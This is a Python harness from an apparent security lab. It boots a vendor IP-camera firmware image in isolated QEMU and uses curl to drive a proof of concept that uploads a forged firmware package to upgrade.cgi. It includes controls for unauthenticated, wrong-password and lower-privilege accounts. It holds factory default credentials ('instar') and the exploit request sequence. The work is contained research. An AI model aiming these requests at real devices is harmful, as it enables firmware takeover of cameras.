#!/usr/bin/env python3
"""Boot the B05-19 PoC initramfs with the vendor web server (labmode=web) and drive upgrade.cgi over HTTP.

usage: run_web.py <workdir> <outdir> <run-name>
  <workdir>/_work/rootfs.cpio.gz and <workdir>/_work/poc_update*.pkg come from poc/emu/build.sh.
  Network: QEMU user mode, restrict=on, exactly one host forward 127.0.0.1:<port> -> guest 192.168.0.158:80.
  Writes <outdir>/{console.log,qemu.stderr,results.json,probes.txt,*.http,*.stderr}.
"""
import json
import os
import re
import shlex
import signal
import socket
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

work, out, name = Path(sys.argv[1]), Path(sys.argv[2]), sys.argv[3]
out.mkdir(parents=True, exist_ok=True)
GUEST = "192.168.0.158"
kernel = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"
with socket.socket() as s:
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
cmd = ["qemu-system-arm", "-name", "B05-19-web", "-machine", "virt,highmem=off", "-cpu", "cortex-a15",
       "-accel", "tcg", "-m", "256", "-smp", "1", "-no-reboot", "-display", "none", "-monitor", "none",
       "-serial", "file:" + str(out / "console.log"), "-kernel", str(kernel),
       "-initrd", str(work / "_work/rootfs.cpio.gz"),
       "-append", "console=ttyAMA0,115200 rdinit=/init panic=-1 loglevel=4 labmode=web",
       "-netdev", "user,id=n0,restrict=on,net=192.168.0.0/24,host=192.168.0.2,dhcpstart=" + GUEST
       + ",hostfwd=tcp:127.0.0.1:%d-%s:80" % (port, GUEST),
       "-device", "virtio-net-device,netdev=n0"]
log = out / "console.log"
log.write_bytes(b"")
res = {"name": name, "start": datetime.now(timezone.utc).isoformat(), "command": shlex.join(cmd),
       "host_port": port, "guest": GUEST + ":80", "probes": []}
base = "http://127.0.0.1:%d" % port
auth = "admin:instar"


def save():
    (out / "results.json").write_text(json.dumps(res, indent=2) + "\n")


def compact(args):
    """short listing for probes.txt: the fixed curl options and -H headers are left out"""
    out_l, it = [], iter(args)
    for a in it:
        if a in ("-q", "--http1.1", "-sS", "--raw", "-i", "-H"):
            if a == "-H":
                next(it)
            continue
        if a in ("--noproxy", "--connect-timeout", "--max-time"):
            next(it)
            continue
        m = re.match(r"^([^=]*=)?(@)(/[^;]*)()(;.*)?$", a)
        if m:
            a = (m.group(1) or "") + "@" + os.path.basename(m.group(3)) + (m.group(5) or "")
        if a.startswith("/") and "@" not in a:
            a = os.path.basename(a)
        out_l.append(shlex.quote(a) if re.search(r"[\s'\"?&;]", a) else a)
    return "$ " + " ".join(out_l)


def curl(tag, args):
    full = ["curl", "-q", "--noproxy", "*", "--http1.1", "-sS", "--raw", "-i", "--connect-timeout", "3",
            "--max-time", "20"] + args
    t = time.monotonic()
    r = subprocess.run(full, capture_output=True, timeout=30)
    dt = round(time.monotonic() - t, 2)
    (out / (tag + ".http")).write_bytes(r.stdout)
    (out / (tag + ".stderr")).write_bytes(r.stderr)
    with (out / "probes.txt").open("ab") as f:
        f.write(compact(full).encode() + b"\n" + r.stdout + r.stderr + ("\n[exit=%d, %.2fs]\n\n" % (r.returncode, dt)).encode())
    status = r.stdout.split(b"\r\n", 1)[0].decode("latin-1") if r.stdout else ""
    res["probes"].append({"tag": tag, "time": datetime.now(timezone.utc).isoformat(), "argv": full, "rc": r.returncode,
                          "status": status, "bytes": len(r.stdout), "error": r.stderr.decode("latin-1"),
                          "secs": dt})
    save()
    print("[%s] rc=%d %s bytes=%d err=%r" % (tag, r.returncode, status, len(r.stdout), r.stderr.decode("latin-1").strip()))
    return r


def on_signal(signum, frame):
    raise SystemExit(128 + signum)


for s in (signal.SIGTERM, signal.SIGINT, signal.SIGHUP):
    signal.signal(s, on_signal)
t0 = time.monotonic()
done = False
with (out / "qemu.stderr").open("wb") as err:
    vm = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=err)
    res["pid"] = vm.pid
    save()
    try:
        # 1) wait for the vendor HTTP server (unauthenticated GET must at least be answered)
        while time.monotonic() - t0 < 120:
            if vm.poll() is not None:
                break
            if b"web ready" in log.read_bytes():
                break
            time.sleep(1)
        ready = False
        for _ in range(3):
            r = curl("00-root-noauth", ["-H", "Host: " + GUEST, "-H", "Connection: close", base + "/"])
            if r.stdout:
                ready = True
                break
            time.sleep(2)
        res["http_ready"] = ready
        if ready:
            # attacker-model check: the same forged package WITHOUT credentials and with a wrong password
            pkg = "-setting_file=@" + str(work / "_work/poc_update.pkg") + ";filename=poc.pkg"
            curl("00b-upgrade-noauth", ["-H", "Host: " + GUEST, "-H", "Connection: close", "-F", pkg,
                                        base + "/upgrade.cgi?-filename=poc.pkg"])
            curl("00c-upgrade-badpw", ["-u", "admin:wrong", "-H", "Host: " + GUEST, "-H", "Connection: close",
                                       "-F", pkg, base + "/upgrade.cgi?-filename=poc.pkg"])
            curl("01-update-page", ["-u", auth, "-H", "Host: " + GUEST, "-H", "Connection: close", base + "/update.html"])
            # what the Web UI does first: param.cgi?cmd=insu&-arg=873284 -> touch /mnt/mtd/ipc/update.flag0
            curl("02-insu-873284", ["-u", auth, "-H", "Host: " + GUEST, "-H", "Connection: close",
                                     base + "/param.cgi?cmd=insu&-arg=873284"])
            # 1b) role check: the two lower-privileged factory accounts (user / guest, password instar) with the
            #     REJECTING package - a 400 would mean "authorised, token bad", 401/403 means "not allowed"
            for acct in ("user", "guest"):
                curl("02a-index-%s" % acct, ["-u", acct + ":instar", "-H", "Host: " + GUEST,
                                              "-H", "Connection: close", base + "/"])     # is the account valid at all?
                curl("02%s-badflag-%s" % ("b" if acct == "user" else "c", acct),
                     ["-u", acct + ":instar", "-H", "Host: " + GUEST, "-H", "Connection: close",
                      "-F", "-setting_file=@" + str(work / "_work/poc_update_badflag.pkg") + ";filename=bad.pkg",
                      base + "/upgrade.cgi?-filename=bad.pkg"])
            # 2) negative control: same package, flag word changed by one -> vendor check must reject
            curl("03-upgrade-badflag", ["-u", auth, "-H", "Host: " + GUEST, "-H", "Connection: close",
                                        "-F", "-setting_file=@" + str(work / "_work/poc_update_badflag.pkg") + ";filename=bad.pkg",
                                        base + "/upgrade.cgi?-filename=bad.pkg"])
            # 3) the forged package: vendor name check prints the attacker-chosen vendor string and accepts
            curl("04-upgrade-forged", ["-u", auth, "-H", "Host: " + GUEST, "-H", "Connection: close",
                                       "-F", "-setting_file=@" + str(work / "_work/poc_update.pkg") + ";filename=poc.pkg",
                                       base + "/upgrade.cgi?-filename=poc.pkg"])
            done = True
        # 2) wait for the guest to finish (it prints its state 60 s after "web ready") or the deadline
        while vm.poll() is None and time.monotonic() - t0 < 300:
            if b"[lab] poc done" in log.read_bytes():
                time.sleep(3)
                break
            time.sleep(1)
    finally:
        if vm.poll() is None:
            vm.kill()
res["end"] = datetime.now(timezone.utc).isoformat()
res["exit"] = vm.returncode
res["elapsed_s"] = round(time.monotonic() - t0, 1)
text = log.read_bytes().decode("latin-1")
res["poc_done"] = "[lab] poc done" in text
res["poc_started"] = done
(out / "results.json").write_text(json.dumps(res, indent=2) + "\n")
print(json.dumps({k: v for k, v in res.items() if k not in ("command", "probes")}, indent=2))
